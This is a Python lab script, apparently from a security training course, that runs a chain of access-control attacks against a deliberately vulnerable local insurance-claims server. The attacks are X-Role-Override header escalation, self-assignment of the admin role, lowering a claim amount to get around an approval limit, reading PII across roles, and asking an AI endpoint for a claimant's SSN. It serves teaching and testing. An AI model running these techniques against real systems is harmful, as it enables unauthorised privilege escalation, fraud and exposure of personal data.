# attack_simulator.py
# Full automated IAM/access control attack simulation for Lab E
# Chains all four attack categories in sequence against the live server
# InsureGuard Corp — Day 03 Lab E — Access Control Lab

import httpx
import asyncio
import time

API_BASE = "http://localhost:8000"

CREDENTIALS = {
    "alice_clerk":   ("alice_chen",  "Claims2024!"),
    "bob_adjuster":  ("bob_patel",   "Adjuster99"),
    "carol_super":   ("carol_ross",  "Supervisor1"),
    "dave_manager":  ("dave_kim",    "Manager123"),
    "eve_admin":     ("eve_admin",   "Admin@1234"),
    "frank_temp":    ("frank_temp",  "Temp2024"),
}


def login(username: str, password: str) -> str | None:
    try:
        r = httpx.post(f"{API_BASE}/auth/login",
                       json={"username": username, "password": password}, timeout=10.0)
        return r.json().get("session_token") if r.status_code == 200 else None
    except Exception:
        return None


def headers(token: str, role_override: str = None) -> dict:
    h = {"Authorization": f"Bearer {token}"}
    if role_override:
        h["X-Role-Override"] = role_override
    return h


# ─────────────────────────────────────────────────────────────────────────────
# Category 1: IAM Misconfiguration Discovery
# ─────────────────────────────────────────────────────────────────────────────

def sim_iam_discovery() -> dict:
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  SIM 1: IAM Misconfiguration Discovery                  │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    for key, (uname, pwd) in CREDENTIALS.items():
        token = login(uname, pwd)
        if not token:
            continue
        r = httpx.get(f"{API_BASE}/users", headers=headers(token), timeout=10.0)
        results[key] = r.status_code
        role = key.split("_")[-1]
        flag = " ← SHOULD BE DENIED FOR CLERK/ADJUSTER" if r.status_code == 200 and \
               role in ("clerk", "adjuster") else ""
        print(f"  GET /users as {uname:<18}: {r.status_code}{flag}")

    policy_conflict = results.get("alice_clerk") == 200
    print(f"\n  ABAC policy conflict (clerk reads users): "
          f"{'⚠ CONFIRMED' if policy_conflict else '✓ NOT FOUND'}")
    return results


# ─────────────────────────────────────────────────────────────────────────────
# Category 2: Privilege Escalation via Role Override
# ─────────────────────────────────────────────────────────────────────────────

def sim_privilege_escalation() -> dict:
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  SIM 2: Privilege Escalation Attacks                    │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    token = login("alice_chen", "Claims2024!")
    if not token:
        return {}
    print(f"\n  [2.1] Role override header attack as alice_chen (clerk)")

    for override in ["supervisor", "manager", "admin"]:
        r = httpx.get(f"{API_BASE}/admin/audit",
                      headers=headers(token, override), timeout=10.0)
        escalated = r.status_code == 200
        print(f"  X-Role-Override: {override:<12} → /admin/audit: {r.status_code} "
              f"{'← ESCALATED!' if escalated else 'BLOCKED'}")
        results[f"override_{override}"] = escalated

    print(f"\n  [2.2] Persistent escalation: assign admin role to self")
    r = httpx.post(f"{API_BASE}/users/USR001/role",
                   headers=headers(token, "admin"),
                   json={"target_user_id": "USR001", "new_role": "admin"},
                   timeout=10.0)
    persistent = r.status_code == 200
    print(f"  POST /users/USR001/role → admin (with override): {r.status_code} "
          f"{'← PERSISTENT ESCALATION!' if persistent else 'BLOCKED'}")
    results["persistent_escalation"] = persistent

    if persistent:
        token2 = login("alice_chen", "Claims2024!")
        r2 = httpx.get(f"{API_BASE}/admin/audit", headers=headers(token2), timeout=10.0)
        print(f"  Fresh login, no override, /admin/audit: {r2.status_code} "
              f"{'← ADMIN WITHOUT OVERRIDE' if r2.status_code == 200 else 'BLOCKED'}")
        results["admin_without_override"] = r2.status_code == 200

        # Reset alice to clerk for next tests
        admin_token = login("eve_admin", "Admin@1234")
        if admin_token:
            httpx.post(f"{API_BASE}/users/USR001/role",
                       headers=headers(admin_token),
                       json={"target_user_id": "USR001", "new_role": "clerk"},
                       timeout=10.0)
            print(f"  [RESET] alice_chen role restored to clerk")

    return results


# ─────────────────────────────────────────────────────────────────────────────
# Category 3: ABAC Policy Bypass and PII Exposure
# ─────────────────────────────────────────────────────────────────────────────

def sim_abac_bypass() -> dict:
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  SIM 3: ABAC Policy Bypass & PII Exposure               │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    print(f"\n  [3.1] PII access across all roles")
    for key, (uname, pwd) in CREDENTIALS.items():
        token = login(uname, pwd)
        if not token:
            continue
        r = httpx.get(f"{API_BASE}/claims/CLM-003", headers=headers(token), timeout=10.0)
        if r.status_code == 200:
            data     = r.json()
            has_pii  = bool(data.get("pii"))
            role_str = key.split("_")[-1]
            print(f"  {uname:<18} ({role_str:<12}): PII={has_pii} "
                  f"{'← ALL ROLES SEE PII (P005 conflict)' if has_pii else ''}")
            results[f"pii_{key}"] = has_pii

    print(f"\n  [3.2] Approval limit bypass via amount manipulation")
    token = login("bob_patel", "Adjuster99")
    if token:
        # CLM-002 is $45,000 — above adjuster limit
        r1 = httpx.post(f"{API_BASE}/claims/CLM-002/approve",
                        headers=headers(token), timeout=10.0)
        print(f"  Direct approve $45k as adjuster: {r1.status_code} "
              f"{'BLOCKED ✓' if r1.status_code == 403 else '← APPROVED'}")

        r2 = httpx.patch(f"{API_BASE}/claims/CLM-002",
                         headers=headers(token), json={"amount": 9000}, timeout=10.0)
        print(f"  Lower amount to $9,000: {r2.status_code} "
              f"{'← AMOUNT CHANGED' if r2.status_code == 200 else 'BLOCKED ✓'}")

        if r2.status_code == 200:
            r3 = httpx.post(f"{API_BASE}/claims/CLM-002/approve",
                            headers=headers(token), timeout=10.0)
            bypass = r3.status_code == 200
            print(f"  Approve at $9,000: {r3.status_code} "
                  f"{'← LIMIT BYPASS!' if bypass else 'BLOCKED ✓'}")
            results["approval_bypass"] = bypass

            # Reset amount
            admin_token = login("eve_admin", "Admin@1234")
            if admin_token:
                httpx.patch(f"{API_BASE}/claims/CLM-002",
                            headers=headers(admin_token),
                            json={"amount": 45000, "status": "under_review"}, timeout=10.0)
                print(f"  [RESET] CLM-002 amount and status restored")

    return results


# ─────────────────────────────────────────────────────────────────────────────
# Category 4: Least Privilege Violations
# ─────────────────────────────────────────────────────────────────────────────

def sim_least_privilege() -> dict:
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  SIM 4: Least Privilege Violations                      │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    print(f"\n  [4.1] Temp contractor (frank_temp) with manager role")
    token = login("frank_temp", "Temp2024")
    if token:
        tests = [
            ("GET",   "/claims/CLM-005", None,             "Read $890k claim"),
            ("PATCH", "/claims/CLM-005", {"amount": 999999}, "Inflate claim amount"),
            ("POST",  "/claims/CLM-005/approve", None,     "Approve $890k"),
            ("GET",   "/users",          None,              "List all users"),
        ]
        for method, path, body, label in tests:
            if method == "GET":
                r = httpx.get(f"{API_BASE}{path}", headers=headers(token), timeout=10.0)
            elif method == "PATCH":
                r = httpx.patch(f"{API_BASE}{path}", headers=headers(token),
                                json=body, timeout=10.0)
            elif method == "POST":
                r = httpx.post(f"{API_BASE}{path}", headers=headers(token), timeout=10.0)
            flag = " ← EXCESS PRIVILEGE!" if r.status_code == 200 else " ✓ BLOCKED"
            print(f"  frank_temp | {label:<28}: {r.status_code}{flag}")
            results[f"frank_{label.replace(' ', '_')}"] = r.status_code == 200

        # Reset CLM-005 if it was inflated
        admin_token = login("eve_admin", "Admin@1234")
        if admin_token:
            httpx.patch(f"{API_BASE}/claims/CLM-005",
                        headers=headers(admin_token),
                        json={"amount": 890000, "status": "pending_manager"}, timeout=10.0)

    print(f"\n  [4.2] AI query with PII for low-privilege user")
    token = login("alice_chen", "Claims2024!")
    if token:
        r = httpx.post(f"{API_BASE}/ai/query",
                       headers=headers(token),
                       json={"claim_id": "CLM-001", "question": "What is the claimant's SSN?"},
                       timeout=10.0)
        if r.status_code == 200:
            context = r.json().get("context_used", {})
            pii_in_response = bool(context.get("pii_exposed"))
            print(f"  Clerk AI query on CLM-001: {r.status_code} | "
                  f"PII in response: {pii_in_response} "
                  f"{'← PII EXPOSED TO CLERK!' if pii_in_response else ''}")
            results["clerk_ai_pii_exposed"] = pii_in_response

    return results


# ─────────────────────────────────────────────────────────────────────────────
# Full simulation
# ─────────────────────────────────────────────────────────────────────────────

def run_full_simulation():
    print("\n" + "=" * 65)
    print("  IAM ACCESS CONTROL ATTACK SIMULATION — InsureGuard")
    print("  Day 03 — Lab E | MITRE ATLAS: AML.T0045 | OWASP API1/5")
    print("=" * 65)

    try:
        r = httpx.get(f"{API_BASE}/health", timeout=5.0)
        print(f"\n  Server: {r.json()}")
    except Exception:
        print(f"\n  [ERROR] Server not reachable at {API_BASE}")
        print(f"  Start: uvicorn iam_server:app --host 0.0.0.0 --port 8000")
        return

    r1 = sim_iam_discovery()
    r2 = sim_privilege_escalation()
    r3 = sim_abac_bypass()
    r4 = sim_least_privilege()

    print("\n" + "=" * 65)
    print("  SIMULATION SUMMARY")
    print("=" * 65)

    policy_conflict = r1.get("alice_clerk") == 200
    override_works  = any(r2.get(f"override_{role}") for role in ("supervisor","manager","admin"))
    persistent_esc  = r2.get("persistent_escalation", False)
    approval_bypass = r3.get("approval_bypass", False)
    pii_count       = sum(1 for k, v in r3.items() if k.startswith("pii_") and v)
    contractor_exc  = sum(1 for k, v in r4.items() if k.startswith("frank_") and v)

    print(f"  ABAC policy conflict (clerk reads users) : {'⚠ CONFIRMED' if policy_conflict else '✓ OK'}")
    print(f"  Role override header escalation          : {'⚠ WORKS' if override_works else '✓ Blocked'}")
    print(f"  Persistent role escalation               : {'⚠ SUCCEEDED' if persistent_esc else '✓ Blocked'}")
    print(f"  Approval limit bypass                    : {'⚠ SUCCEEDED' if approval_bypass else '✓ Blocked'}")
    print(f"  PII exposed to {pii_count}/6 roles                 : {'⚠ OVEREXPOSED' if pii_count > 2 else '✓ OK'}")
    print(f"  Contractor excess privileges ({contractor_exc} actions) : {'⚠ VIOLATION' if contractor_exc > 1 else '✓ OK'}")
    print()
    print(f"  Events logged: index=ai_security lab=Day03-LabE-AccessControl")
    print("=" * 65)


if __name__ == "__main__":
    run_full_simulation()
